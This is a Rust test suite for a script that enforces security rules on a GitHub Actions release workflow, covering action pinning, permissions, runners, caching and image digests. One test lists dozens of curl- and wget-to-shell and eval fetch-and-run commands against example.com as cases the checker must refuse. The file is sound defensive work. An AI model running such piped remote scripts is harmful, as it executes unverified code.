//! scripts/release/workflow-check holds the release workflow to its rules
//! (P2's plan, part 7, "7c: workflow graph"). Each test breaks one rule in a
//! copy of tests/fixtures/workflow-check/good.yml, which passes, and the
//! check must refuse it, naming that rule. The real
//! .github/workflows/release.yml must pass.

mod common;

use std::path::{Path, PathBuf};
use std::process::{Command, Output};

use common::{output_within, text, write_exec};

const TAG_IF: &str = "github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')";
const SHA: &str = "3d3c42e5aac5ba805825da76410c181273ba90b1";

fn root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

fn good() -> String {
    std::fs::read_to_string(root().join("tests/fixtures/workflow-check/good.yml")).unwrap()
}

/// good.yml with `from`, which must occur exactly once, replaced by `to`.
fn broken(from: &str, to: &str) -> String {
    let text = good();
    assert_eq!(
        text.matches(from).count(),
        1,
        "the fixture holds {from:?} once"
    );
    text.replacen(from, to, 1)
}

/// An empty git repo: nothing tracked.
fn repo() -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    let out = output_within(
        Command::new("git")
            .args(["init", "-q"])
            .current_dir(dir.path()),
    );
    assert!(out.status.success(), "{}", text(&out));
    dir
}

fn check_in(workflow: &str, repo: &Path) -> Output {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("release.yml");
    std::fs::write(&file, workflow).unwrap();
    output_within(
        Command::new(root().join("scripts/release/workflow-check"))
            .arg(&file)
            .arg("--repo")
            .arg(repo),
    )
}

fn check(workflow: &str) -> Output {
    let repo = repo();
    check_in(workflow, repo.path())
}

#[track_caller]
fn assert_refused(out: &Output, problem: &str) {
    assert_eq!(out.status.code(), Some(1), "{}", text(out));
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains(problem),
        "stderr doesn't name {problem:?}:\n{stderr}"
    );
    assert_eq!(
        stderr.lines().count(),
        1,
        "the fixture breaks one rule:\n{stderr}"
    );
}

#[track_caller]
fn assert_passes(out: &Output, jobs: usize) {
    assert_eq!(out.status.code(), Some(0), "{}", text(out));
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains(&format!("{jobs} jobs, every rule holds")),
        "{stdout}"
    );
}

#[test]
fn the_good_fixture_passes() {
    assert_passes(&check(&good()), 6);
}

#[test]
fn the_release_workflow_passes() {
    let out = output_within(
        Command::new(root().join("scripts/release/workflow-check"))
            .arg(root().join(".github/workflows/release.yml"))
            .arg("--repo")
            .arg(root()),
    );
    assert_eq!(out.status.code(), Some(0), "{}", text(&out));
    assert!(
        String::from_utf8_lossy(&out.stdout).contains("every rule holds"),
        "{}",
        text(&out)
    );
}

#[test]
fn a_file_that_isnt_a_workflow_is_refused_as_usage() {
    let out = check("just: [a list\n");
    assert_eq!(out.status.code(), Some(2), "{}", text(&out));
}

// 1. Every publish job needs artifact-check.

#[test]
fn a_publish_job_not_needing_artifact_check_is_refused() {
    let out = check(&broken(
        "  publish-rubygems:\n    needs: artifact-check",
        "  publish-rubygems:\n    needs: build",
    ));
    assert_refused(&out, "publish-rubygems doesn't need artifact-check");
}

// 2. The publish jobs, verify-published and github-release run on a tag push
// only, and nothing runs whatever came before.

#[test]
fn a_publish_job_whose_if_isnt_exactly_the_tag_push_is_refused() {
    let out = check(&broken(
        &format!("needs: [artifact-check]\n    if: {TAG_IF}"),
        "needs: [artifact-check]\n    if: startsWith(github.ref, 'refs/tags/v')",
    ));
    assert_refused(&out, &format!("publish-npm's if: must be exactly {TAG_IF}"));
}

#[test]
fn github_release_without_an_if_is_refused() {
    let out = check(&broken(
        &format!("needs: [verify-published]\n    if: {TAG_IF}\n"),
        "needs: [verify-published]\n",
    ));
    assert_refused(
        &out,
        &format!("github-release's if: must be exactly {TAG_IF}"),
    );
}

#[test]
fn verify_published_whose_if_isnt_exactly_the_tag_push_is_refused() {
    let out = check(&broken(
        &format!("needs: [publish-npm, publish-rubygems]\n    if: {TAG_IF}"),
        &format!("needs: [publish-npm, publish-rubygems]\n    if: ${{{{ {TAG_IF} }}}}"),
    ));
    assert_refused(
        &out,
        &format!("verify-published's if: must be exactly {TAG_IF}"),
    );
}

#[test]
fn a_step_that_runs_always_is_refused() {
    let out = check(&broken(
        "      - run: echo checked",
        "      - if: always()\n        run: echo checked",
    ));
    assert_refused(
        &out,
        "artifact-check: an if: holds always() or !cancelled()",
    );
}

#[test]
fn a_job_that_runs_unless_cancelled_is_refused() {
    let out = check(&broken(
        "    needs: [build]\n",
        "    needs: [build]\n    if: ${{ !cancelled() }}\n",
    ));
    assert_refused(
        &out,
        "artifact-check: an if: holds always() or !cancelled()",
    );
}

// 3. Only the publish jobs have an environment, exactly `release`, or
// id-token: write.

#[test]
fn an_environment_on_another_job_is_refused() {
    let out = check(&broken(
        "    runs-on: macos-latest\n    steps:\n      - run: echo verified",
        "    runs-on: macos-latest\n    environment: release\n    steps:\n      - run: echo verified",
    ));
    assert_refused(
        &out,
        "verify-published has an environment, which only publish-* jobs may have",
    );
}

#[test]
fn a_publish_job_with_another_environment_is_refused() {
    let out = check(&broken(
        "    environment: release\n    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - uses: actions/setup-node",
        "    environment: staging\n    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - uses: actions/setup-node",
    ));
    assert_refused(&out, "publish-npm's environment must be exactly release");
}

#[test]
fn a_publish_job_without_an_environment_is_refused() {
    let out = check(&broken(
        "    environment: release\n    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - uses: rubygems",
        "    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - uses: rubygems",
    ));
    assert_refused(
        &out,
        "publish-rubygems's environment must be exactly release",
    );
}

#[test]
fn id_token_write_on_another_job_is_refused() {
    let out = check(&broken(
        "      contents: write\n",
        "      contents: write\n      id-token: write\n",
    ));
    assert_refused(
        &out,
        "github-release has id-token: write, which only publish-* jobs may have",
    );
}

#[test]
fn id_token_write_at_the_top_level_is_refused() {
    let out = check(&broken(
        "permissions:\n  contents: read\n\nconcurrency",
        "permissions:\n  contents: read\n  id-token: write\n\nconcurrency",
    ));
    assert_refused(
        &out,
        "the workflow has id-token: write, which only publish-* jobs may have",
    );
}

// 4. The top level reads the repo and nothing more; only github-release
// writes, and only contents.

#[test]
fn top_level_write_permissions_are_refused() {
    let out = check(&broken(
        "permissions:\n  contents: read\n\nconcurrency",
        "permissions:\n  contents: write\n\nconcurrency",
    ));
    assert_refused(
        &out,
        "the top-level permissions must be exactly contents: read",
    );
}

#[test]
fn contents_write_on_another_job_is_refused() {
    let out = check(&broken(
        "    runs-on: macos-latest\n    steps:\n      - run: echo verified",
        "    runs-on: macos-latest\n    permissions:\n      contents: write\n    steps:\n      - run: echo verified",
    ));
    assert_refused(
        &out,
        "verify-published asks for contents: write; only github-release may write, and only contents",
    );
}

#[test]
fn write_all_on_a_job_is_refused() {
    let out = check(&broken(
        "    needs: [build]\n",
        "    needs: [build]\n    permissions: write-all\n",
    ));
    assert_refused(
        &out,
        "artifact-check asks for write-all; only github-release may write, and only contents",
    );
}

// 5. github-release needs verify-published, which needs every publish job.

#[test]
fn github_release_not_needing_verify_published_is_refused() {
    let out = check(&broken(
        "needs: [verify-published]",
        "needs: [artifact-check]",
    ));
    assert_refused(&out, "github-release doesn't need verify-published");
}

#[test]
fn verify_published_not_needing_every_publish_job_is_refused() {
    let out = check(&broken(
        "needs: [publish-npm, publish-rubygems]",
        "needs: [publish-npm]",
    ));
    assert_refused(&out, "verify-published doesn't need publish-rubygems");
}

// 6. Every action is pinned by a full commit SHA, with its version.

const PIN_PROBLEM: &str = "isn't owner/repo@<40-hex SHA> followed by a # v<version> comment";

#[test]
fn an_action_pinned_by_a_tag_is_refused() {
    let out = check(&broken(
        "jdx/mise-action@924e7c586e33d7d4bae9c14e26c5d22e2beb6e78 # v5.3.0",
        "jdx/mise-action@v5.3.0",
    ));
    assert_refused(&out, PIN_PROBLEM);
}

#[test]
fn an_action_without_its_version_comment_is_refused() {
    let out = check(&broken(
        &format!("actions/checkout@{SHA} # v7.0.1"),
        &format!("actions/checkout@{SHA}"),
    ));
    assert_refused(&out, PIN_PROBLEM);
}

#[test]
fn an_action_named_in_flow_style_is_refused() {
    let out = check(&broken(
        "      - run: echo released",
        &format!(
            "      - {{ uses: actions/checkout@{SHA}, with: {{ persist-credentials: false }} }}"
        ),
    ));
    assert_refused(&out, "a uses: isn't on a line of its own");
}

// 7. Every checkout keeps no credentials.

#[test]
fn a_checkout_keeping_credentials_is_refused() {
    let out = check(&broken(
        "persist-credentials: false",
        "persist-credentials: true",
    ));
    assert_refused(
        &out,
        "build: actions/checkout needs persist-credentials: false",
    );
}

#[test]
fn a_checkout_without_inputs_is_refused() {
    let out = check(&broken(
        "      - run: echo verified",
        &format!("      - uses: actions/checkout@{SHA} # v7.0.1\n      - run: echo verified"),
    ));
    assert_refused(
        &out,
        "verify-published: actions/checkout needs persist-credentials: false",
    );
}

// 8. Only GitHub-hosted runners.

const HOSTED_PROBLEM: &str = "not a GitHub-hosted runner";

#[test]
fn a_self_hosted_runner_is_refused() {
    let out = check(&broken(
        "    needs: [build]\n    runs-on: macos-latest",
        "    needs: [build]\n    runs-on: [self-hosted, linux]",
    ));
    assert_refused(
        &out,
        &format!("artifact-check runs on [self-hosted, linux], {HOSTED_PROBLEM}"),
    );
}

#[test]
fn the_checks_runner_variable_is_refused() {
    let out = check(&broken(
        "    needs: [build]\n    runs-on: macos-latest",
        "    needs: [build]\n    runs-on: ${{ vars.CHECKS_RUNNER }}",
    ));
    assert_refused(
        &out,
        &format!("artifact-check runs on ${{{{ vars.CHECKS_RUNNER }}}}, {HOSTED_PROBLEM}"),
    );
}

#[test]
fn a_self_hosted_label_in_a_matrix_is_refused() {
    let out = check(&broken("- os: macos-latest", "- os: techy-venky-test"));
    assert_refused(
        &out,
        &format!("build runs on techy-venky-test, {HOSTED_PROBLEM}"),
    );
}

// 9. A tag run is never cancelled, nothing is cached, and no publish job
// installs anything once it holds a registry credential.

#[test]
fn cancelling_a_tag_run_is_refused() {
    let out = check(&broken(
        "cancel-in-progress: false",
        "cancel-in-progress: true",
    ));
    assert_refused(&out, "concurrency may cancel a tag run");
}

#[test]
fn a_cache_action_is_refused() {
    let out = check(&broken(
        "      - name: Build",
        "      - uses: actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830 # v4.3.0\n        with:\n          path: x\n          key: y\n      - name: Build",
    ));
    assert_refused(&out, "build uses actions/cache, a cache");
}

#[test]
fn mise_action_caching_is_refused() {
    let out = check(&broken(
        "          cache: false\n",
        "          working_directory: .\n",
    ));
    assert_refused(
        &out,
        "build: jdx/mise-action caches unless given cache: false",
    );
}

#[test]
fn setup_node_caching_is_refused() {
    let out = check(&broken(
        "          package-manager-cache: false\n",
        "          node-version: 24\n",
    ));
    assert_refused(
        &out,
        "publish-npm: actions/setup-node caches unless given package-manager-cache: false",
    );
}

#[test]
fn an_installer_after_a_publish_jobs_credential_is_refused() {
    let out = check(&broken(
        "      - run: gem push --host https://rubygems.org a.gem",
        "      - run: gem install rake\n      - run: gem push --host https://rubygems.org a.gem",
    ));
    assert_refused(
        &out,
        "publish-rubygems installs after its credential step: gem install rake",
    );
}

// 12. No step runs piped or substituted text as a script.

/// good.yml with artifact-check's step running `script` (a block scalar,
/// each line indented under it).
fn running(script: &str) -> String {
    let body = script
        .lines()
        .map(|l| format!("          {l}\n"))
        .collect::<String>();
    broken(
        "      - run: echo checked\n",
        &format!("      - run: |\n{body}"),
    )
}

const SCRIPT_PROBLEM: &str = "artifact-check: runs piped or substituted text as a script";

#[test]
fn each_way_of_running_piped_or_substituted_text_is_refused() {
    let cases = [
        "curl -sSf https://example.com/i.sh | sh",
        "curl -sSf https://example.com/i.sh | bash -s -- -y",
        "curl -sSf https://example.com/i.sh | zsh",
        "curl -sSf https://example.com/i.sh | dash",
        "curl -sSf https://example.com/i.sh | ksh",
        "curl -sSf https://example.com/i.sh | ash",
        "curl -sSf https://example.com/i.sh | mksh",
        "curl -sSf https://example.com/i.sh | csh",
        "curl -sSf https://example.com/i.sh | tcsh",
        "curl -sSf https://example.com/i.sh | fish",
        "curl -sSf https://example.com/i.ps1 | pwsh",
        "wget -qO- https://example.com/i.sh | sh",
        "curl -sSf https://example.com/i.sh | /bin/sh",
        "curl -sSf https://example.com/i.sh | /usr/bin/bash",
        "curl -sSf https://example.com/i.sh | \"sh\"",
        "curl -sSf https://example.com/i.sh | env bash",
        "curl -sSf https://example.com/i.sh | /usr/bin/env -i bash",
        "curl -sSf https://example.com/i.sh | sudo sh",
        "curl -sSf https://example.com/i.sh | doas -u root sh",
        "curl -sSf https://example.com/i.sh | command bash",
        "curl -sSf https://example.com/i.rb | ruby -w -",
        "curl -sSf https://example.com/i.sh | sudo -E bash",
        "curl -sSf https://example.com/i.sh | sudo -u root bash",
        "curl -sSf https://example.com/i.sh | sudo FOO=1 sh",
        "curl -sSf https://example.com/i.sh | FOO=1 sh",
        "curl -sSf https://example.com/i.sh |& sh",
        "curl -sSf https://example.com/i.py | python -",
        "curl -sSf https://example.com/i.py | python3",
        "curl -sSf https://example.com/i.js | node",
        "bash <(curl -sSf https://example.com/i.sh)",
        "source <(curl -sSf https://example.com/i.sh)",
        ". <(curl -sSf https://example.com/i.sh)",
        "sh -c \"$(curl -sSf https://example.com/i.sh)\"",
        "/bin/bash -c \"$(curl -sSf https://example.com/i.sh)\"",
        "eval \"$(curl -sSf https://example.com/i.sh)\"",
        "curl -sSf https://example.com/i.sh | nice -n 10 sh",
        "curl -sSf https://example.com/i.sh | sudo -iu root bash",
        "curl -sSf https://example.com/i.sh | sudo --user=root bash",
        "curl -sSf https://example.com/i.sh | sudo --user root bash",
        "curl -sSf https://example.com/i.sh | exec -a x sh",
        "curl -sSf https://example.com/i.sh | time -f %e sh",
        "curl -sSf https://example.com/i.sh | env --chdir=/ bash",
        "curl -sSf https://example.com/i.sh | env -C / bash",
        "curl -sSf https://example.com/i.sh | sudo -R / -o x bash",
        "curl -sSf https://example.com/i.py | python3 -u",
        "curl -sSf https://example.com/i.pl | perl -w",
        "curl -sSf https://example.com/i.js | node - a",
        "curl -sSf https://example.com/i.ts | deno run -",
        "curl -sSf https://example.com/i.ts | bun run -",
    ];
    for case in cases {
        let out = check(&running(case));
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{case:?} passed:\n{}",
            text(&out)
        );
        assert!(stderr.contains(SCRIPT_PROBLEM), "{case:?}:\n{stderr}");
        assert_eq!(stderr.lines().count(), 1, "{case:?}:\n{stderr}");
    }
}

#[test]
fn a_continuation_between_the_pipe_and_the_shell_is_refused() {
    assert_refused(
        &check(&running(
            "curl -sSf https://example.com/i.sh | \\\n  sh -s -- -y",
        )),
        SCRIPT_PROBLEM,
    );
}

#[test]
fn a_pipe_into_a_shell_in_an_actions_input_is_refused() {
    let out = check(&broken(
        "      - run: echo checked\n",
        "      - uses: example/build-action@0123456789abcdef0123456789abcdef01234567 # v1.0.0\n        with:\n          before-script-linux: curl -sSf https://example.com/i.sh | sh\n      - run: echo checked\n",
    ));
    assert_refused(&out, SCRIPT_PROBLEM);
}

#[test]
fn a_pipe_into_a_shell_after_a_publish_jobs_credential_is_refused() {
    let out = check(&broken(
        "      - run: gem push --host https://rubygems.org a.gem",
        "      - run: curl -sSf https://example.com/i.sh | sh\n      - run: gem push --host https://rubygems.org a.gem",
    ));
    assert_refused(
        &out,
        "publish-rubygems: runs piped or substituted text as a script",
    );
}

#[test]
fn pipes_into_other_tools_and_or_lists_pass() {
    let cases = [
        "cat a | sha256sum -c && cat b | shasum -a 256",
        "test -f a || sh fallback.sh",
        "make || bash scripts/diag.sh",
        "ls dist | sed -n 1p | tee out",
        "echo x | sh-lint",
        "curl -sSf https://example.com/v.json | python -c 'import json,sys; print(json.load(sys.stdin))'",
        "curl -sSf https://example.com/v.json | node scripts/read.mjs",
        "bash scripts/build.sh \"$(cat version)\"",
        "curl -sSf https://example.com/v.json | python3 -m json.tool",
        "cat notes | perl -ne 'print if /x/'",
    ];
    for case in cases {
        let out = check(&running(case));
        assert_eq!(
            out.status.code(),
            Some(0),
            "{case:?} refused:\n{}",
            text(&out)
        );
        assert_passes(&out, 6);
    }
}

// 14. No action that installs unchecked downloads inside the build.

#[test]
fn maturin_action_is_refused() {
    let out = check(&broken(
        "      - run: echo checked\n",
        "      - uses: PyO3/maturin-action@e83996d129638aa358a18fbd1dfb82f0b0fb5d3b # v1.51.0\n      - run: echo checked\n",
    ));
    assert_refused(
        &out,
        "artifact-check uses PyO3/maturin-action, which pipes downloaded installers into sh in its container",
    );
}

// The jobs that install Rust in the manylinux image (node-build-linux,
// py-wheels-linux) check rustup-init against the same version and sums.
#[test]
fn every_rustup_init_install_names_the_same_version_and_sums() {
    let workflow = std::fs::read_to_string(root().join(".github/workflows/release.yml")).unwrap();
    let lines = |marker: &str| -> Vec<String> {
        workflow
            .lines()
            .filter(|l| l.contains(marker))
            .map(|l| l.trim().to_owned())
            .collect()
    };
    for marker in [
        "RUSTUP_VERSION:",
        "x86_64-unknown-linux-gnu) sum=",
        "aarch64-unknown-linux-gnu) sum=",
    ] {
        let found = lines(marker);
        assert_eq!(found.len(), 2, "{marker}: {found:?}");
        assert_eq!(found[0], found[1], "{marker}");
    }
}

/// `job`'s lines in release.yml: from its key to the next job's.
fn release_job(job: &str) -> Vec<String> {
    let workflow = std::fs::read_to_string(root().join(".github/workflows/release.yml")).unwrap();
    let is_job_key = |l: &str| {
        l.len() > 3
            && l.starts_with("  ")
            && !l.starts_with("   ")
            && !l.starts_with("  #")
            && l.ends_with(':')
    };
    let lines: Vec<&str> = workflow.lines().collect();
    let start = lines
        .iter()
        .position(|l| *l == format!("  {job}:"))
        .unwrap_or_else(|| panic!("release.yml has no job {job}"));
    let end = lines[start + 1..]
        .iter()
        .position(|l| is_job_key(l))
        .map_or(lines.len(), |i| start + 1 + i);
    lines[start..end]
        .iter()
        .map(|l| l.trim().to_owned())
        .collect()
}

// The wheel build never stamps `-dirty`, the addon build checks the tree
// only before it compiles, and gem-linux sets the commit itself: each job
// fails when the tree is dirty after its build.
#[test]
fn every_native_build_job_checks_the_tree_after_its_build() {
    for job in [
        "node-build-darwin",
        "node-build-linux",
        "py-wheels-darwin",
        "py-wheels-linux",
        "gem-darwin",
        "gem-linux",
    ] {
        let lines = release_job(job);
        let build = lines
            .iter()
            .position(|l| l == "- name: Build")
            .unwrap_or_else(|| panic!("{job} has no Build step"));
        let guard = lines
            .iter()
            .position(|l| l.starts_with("dirty=$(git status --porcelain"))
            .unwrap_or_else(|| panic!("{job} doesn't check the tree"));
        assert!(guard > build, "{job} checks the tree before its build");
        assert!(
            lines[guard..].iter().any(|l| l == "exit 1"),
            "{job}'s check never fails"
        );
    }
}

const PACKAGE_AGAIN: &str = "cargo package --locked --no-verify -p nmax-core -p nmax-html -p nmax-fetch -p nmax-source -p nmax-macros -p nmax -p nullius-maximus";
const SAME_CRATES: &str = "scripts/release/same-crates manifest.json target/package";

/// The index of the first line of `job`'s lines that `find` accepts.
fn line_of(job: &str, lines: &[String], what: &str, find: impl Fn(&str) -> bool) -> usize {
    lines
        .iter()
        .position(|l| find(l))
        .unwrap_or_else(|| panic!("{job} has no {what}"))
}

// cargo publish packages the crates again: publish-crates checks those
// bytes against the manifest before its auth step, and artifact-check
// checks a repackage on another runner (macOS, not crates-package's
// ubuntu) in every dry run.
#[test]
fn the_crates_are_packaged_again_and_checked_against_the_manifest() {
    let lines = release_job("publish-crates");
    let manifest = line_of("publish-crates", &lines, "manifest download", |l| {
        l == "name: manifest"
    });
    let package = line_of("publish-crates", &lines, "repackage", |l| {
        l == PACKAGE_AGAIN
    });
    let same = line_of("publish-crates", &lines, "same-crates", |l| {
        l == SAME_CRATES
    });
    let auth = line_of("publish-crates", &lines, "auth step", |l| {
        l.starts_with("- uses: rust-lang/crates-io-auth-action@")
    });
    assert!(
        manifest < same && package < same && same < auth,
        "{lines:#?}"
    );

    let lines = release_job("artifact-check");
    let check = line_of("artifact-check", &lines, "artifact-check", |l| {
        l.starts_with("scripts/release/artifact-check dist ")
    });
    let package = line_of("artifact-check", &lines, "repackage", |l| {
        l == PACKAGE_AGAIN
    });
    let same = line_of("artifact-check", &lines, "same-crates", |l| {
        l == SAME_CRATES
    });
    assert!(check < same && package < same, "{lines:#?}");
}

// 15. Every container and service image is pinned by digest.

const ARTIFACT_CHECK_JOB: &str = "    runs-on: macos-latest\n    steps:\n      - run: echo checked";
const DIGEST: &str = "sha256:138aa47510791068def4919c447e639cbcf5b40ccd70950015782bfda3f0503f";

#[test]
fn a_container_image_pinned_by_tag_is_refused() {
    let out = check(&broken(
        ARTIFACT_CHECK_JOB,
        "    runs-on: macos-latest\n    container: quay.io/pypa/manylinux_2_28_x86_64:2026.11.27-1\n    steps:\n      - run: echo checked",
    ));
    assert_refused(
        &out,
        "artifact-check's image quay.io/pypa/manylinux_2_28_x86_64:2026.11.27-1 isn't pinned by @sha256: digest",
    );
}

#[test]
fn a_matrix_container_image_pinned_by_tag_is_refused() {
    let out = check(&broken(
        "        include:\n          - os: macos-latest\n    runs-on: ${{ matrix.os }}\n",
        &format!(
            "        include:\n          - os: macos-latest\n        image: [\"q.io/a@{DIGEST}\", \"q.io/b:latest\"]\n    runs-on: ${{{{ matrix.os }}}}\n    container: ${{{{ matrix.image }}}}\n"
        ),
    ));
    assert_refused(
        &out,
        "build's image q.io/b:latest isn't pinned by @sha256: digest",
    );
}

#[test]
fn a_service_image_pinned_by_tag_is_refused() {
    let out = check(&broken(
        ARTIFACT_CHECK_JOB,
        &format!(
            "    runs-on: macos-latest\n    container:\n      image: q.io/a@{DIGEST}\n    services:\n      db:\n        image: postgres:16\n    steps:\n      - run: echo checked"
        ),
    ));
    assert_refused(
        &out,
        "artifact-check's image postgres:16 isn't pinned by @sha256: digest",
    );
}

#[test]
fn images_pinned_by_digest_pass() {
    let out = check(&broken(
        ARTIFACT_CHECK_JOB,
        &format!(
            "    runs-on: macos-latest\n    container: q.io/a:1@{DIGEST}\n    services:\n      db:\n        image: q.io/b@{DIGEST}\n    steps:\n      - run: echo checked"
        ),
    ));
    assert_passes(&out, 6);
}

const INCLUDE: &str = "        include:\n          - os: macos-latest\n";
const FROM_MATRIX: &str = "    container: ${{ matrix.image }}\n";

/// good.yml's build job with its matrix's include replaced by `matrix` and
/// `job` lines added after its runs-on.
fn build_with(matrix: &str, job: &str) -> String {
    broken(
        &format!("{INCLUDE}    runs-on: ${{{{ matrix.os }}}}\n"),
        &format!("{matrix}    runs-on: ${{{{ matrix.os }}}}\n{job}"),
    )
}

#[test]
fn an_image_not_given_as_a_literal_map_string_or_matrix_list_is_refused() {
    let pinned = format!("q.io/a@{DIGEST}");
    let unresolved = "build's image ${{ matrix.image }} isn't pinned by @sha256: digest";
    let cases = [
        // a matrix key, include or include item given as an expression
        (
            format!(
                "        image: ${{{{ fromJSON(vars.IMAGES) }}}}\n{INCLUDE}            image: {pinned}\n"
            ),
            FROM_MATRIX.to_owned(),
            unresolved.to_owned(),
        ),
        (
            format!(
                "        image: [\"{pinned}\"]\n        include: ${{{{ fromJSON(vars.EXTRA) }}}}\n"
            ),
            FROM_MATRIX.to_owned(),
            unresolved.to_owned(),
        ),
        (
            format!(
                "        image: [\"{pinned}\"]\n{INCLUDE}          - ${{{{ fromJSON(vars.ONE) }}}}\n"
            ),
            FROM_MATRIX.to_owned(),
            unresolved.to_owned(),
        ),
        // a nested reference, its list or include item an expression
        (
            format!(
                "        t: [\"${{{{ fromJSON(vars.T) }}}}\", {{image: \"{pinned}\"}}]\n{INCLUDE}"
            ),
            "    container: ${{ matrix.t.image }}\n".to_owned(),
            "build's image ${{ matrix.t.image }} isn't pinned by @sha256: digest".to_owned(),
        ),
        (
            format!(
                "        t: [{{image: \"{pinned}\"}}]\n{INCLUDE}          - t: ${{{{ fromJSON(vars.T) }}}}\n"
            ),
            "    container: ${{ matrix.t.image }}\n".to_owned(),
            "build's image ${{ matrix.t.image }} isn't pinned by @sha256: digest".to_owned(),
        ),
        // a matrix value that is itself a map holding the image
        (
            format!("        c: [{{image: \"{pinned}\"}}]\n{INCLUDE}"),
            "    container: ${{ matrix.c }}\n".to_owned(),
            "isn't pinned by @sha256: digest".to_owned(),
        ),
        // services not a map
        (
            INCLUDE.to_owned(),
            "    services: ${{ fromJSON(vars.SVC) }}\n".to_owned(),
            "build's services must be a map of service ids".to_owned(),
        ),
        (
            INCLUDE.to_owned(),
            format!("    services:\n      - image: {pinned}\n"),
            "build's services must be a map of service ids".to_owned(),
        ),
        // container forms
        (
            INCLUDE.to_owned(),
            "    container:\n      image: q.io/a:1\n".to_owned(),
            "build's image q.io/a:1 isn't pinned".to_owned(),
        ),
        (
            INCLUDE.to_owned(),
            "    container: q.io/a@sha256:138aa475\n".to_owned(),
            "build's image q.io/a@sha256:138aa475 isn't pinned".to_owned(),
        ),
        (
            INCLUDE.to_owned(),
            format!("    container: q.io/a@{}\n", DIGEST.to_uppercase()),
            "isn't pinned by @sha256: digest".to_owned(),
        ),
        (
            INCLUDE.to_owned(),
            format!("    container: [\"{pinned}\"]\n"),
            "isn't pinned by @sha256: digest".to_owned(),
        ),
    ];
    for (matrix, job, problem) in &cases {
        assert_refused(&check(&build_with(matrix, job)), problem);
    }
}

#[test]
fn a_matrix_image_pinned_by_digest_passes() {
    let out = check(&build_with(
        &format!("        image: [\"q.io/a@{DIGEST}\"]\n{INCLUDE}"),
        FROM_MATRIX,
    ));
    assert_passes(&out, 6);
}

// 16. mise-action installs a pinned mise, checked by sha256.

const MISE_SUM: &str = "6fa596291e9758106f761fea4f8e7fac6c3e7ff4714d5c0b9a76e16068db14f6";
const MISE_PROBLEM: &str = "build: jdx/mise-action needs version: X.Y.Z and sha256: 64 hex digits, as literals, workflow env values or per-runner branches of them";
const MISE_EXPR: &str = "${{ runner.os == 'macOS' && env.MISE_SHA256_MACOS_ARM64 || runner.arch == 'ARM64' && env.MISE_SHA256_LINUX_ARM64 || env.MISE_SHA256_LINUX_X64 }}";

/// good.yml with mise-action given `version` and `sha256`, and the workflow `env` lines.
fn mise_with(env: &str, version: &str, sha256: &str) -> String {
    let with = broken(
        &format!("          version: 2026.11.14\n          sha256: {MISE_SUM}\n"),
        &format!("          version: {version}\n          sha256: {sha256}\n"),
    );
    let env = if env.is_empty() {
        String::new()
    } else {
        format!("\nenv:\n{env}")
    };
    with.replacen("\njobs:\n", &format!("{env}\njobs:\n"), 1)
}

fn release_env() -> String {
    [
        "  MISE_VERSION: \"2026.11.14\"".to_owned(),
        format!("  MISE_SHA256_LINUX_X64: {MISE_SUM}"),
        format!("  MISE_SHA256_LINUX_ARM64: {}", "7a".repeat(32)),
        format!("  MISE_SHA256_MACOS_ARM64: {}", "a".repeat(64)),
    ]
    .join("\n")
        + "\n"
}

#[test]
fn mise_action_pinned_by_checked_env_values_passes() {
    let out = check(&mise_with(
        &release_env(),
        "${{ env.MISE_VERSION }}",
        &format!("\"{MISE_EXPR}\""),
    ));
    assert_passes(&out, 6);
}

#[test]
fn mise_action_without_a_version_is_refused() {
    let out = check(&broken("          version: 2026.11.14\n", ""));
    assert_refused(&out, MISE_PROBLEM);
}

#[test]
fn mise_action_without_a_sha256_is_refused() {
    let out = check(&broken(&format!("          sha256: {MISE_SUM}\n"), ""));
    assert_refused(&out, MISE_PROBLEM);
}

#[test]
fn mise_action_given_values_that_pin_nothing_is_refused() {
    let env = release_env();
    let without_x64: String = env
        .lines()
        .filter(|l| !l.contains("MISE_SHA256_LINUX_X64"))
        .map(|l| format!("{l}\n"))
        .collect();
    let short_x64 = env.replace(MISE_SUM, "abc");
    let empty_version = env.replace("\"2026.11.14\"", "\"\"");
    let expr = format!("\"{MISE_EXPR}\"");
    let cases: [(&str, &str, String); 14] = [
        (&without_x64, "${{ env.MISE_VERSION }}", expr.clone()),
        (&short_x64, "${{ env.MISE_VERSION }}", expr.clone()),
        (&empty_version, "${{ env.MISE_VERSION }}", expr.clone()),
        ("", "2026.11.14", "x".to_owned()),
        ("", "2026.11.14", "123".to_owned()),
        ("", "2026.11.14", "\"\"".to_owned()),
        ("", "latest", MISE_SUM.to_owned()),
        ("", "\"\"", MISE_SUM.to_owned()),
        (
            &env,
            "2026.11.14",
            "\"${{ runner.os == 'macOS' && env.MISE_SHA256_MACOS_ARM64 || '' }}\"".to_owned(),
        ),
        (
            &env,
            "2026.11.14",
            "\"${{ env.MISE_SHA256_LINUX_X64 || github.event.inputs.sum }}\"".to_owned(),
        ),
        (
            &env,
            "2026.11.14",
            "\"${{ env.MISE_SHA256_TYPO }}\"".to_owned(),
        ),
        // a condition on the last branch: "false" where it doesn't hold
        (&env, "2026.11.14", "\"${{ runner.os == 'macOS' && env.MISE_SHA256_MACOS_ARM64 || runner.os == 'Linux' && env.MISE_SHA256_LINUX_X64 }}\"".to_owned()),
        // a branch before the last with no condition
        (&env, "2026.11.14", "\"${{ env.MISE_SHA256_MACOS_ARM64 || env.MISE_SHA256_LINUX_X64 }}\"".to_owned()),
        // a condition on something other than the runner
        (&env, "2026.11.14", "\"${{ github.event_name == 'x' && env.MISE_SHA256_MACOS_ARM64 || env.MISE_SHA256_LINUX_X64 }}\"".to_owned()),
    ];
    for (env, version, sha256) in &cases {
        assert_refused(&check(&mise_with(env, version, sha256)), MISE_PROBLEM);
    }
}

#[test]
fn mise_action_named_in_another_case_is_held_to_the_same_rule() {
    let out = check(
        &broken(&format!("          sha256: {MISE_SUM}\n"), "")
            .replace("uses: jdx/mise-action@", "uses: JDX/Mise-Action@"),
    );
    assert_refused(&out, MISE_PROBLEM);
}

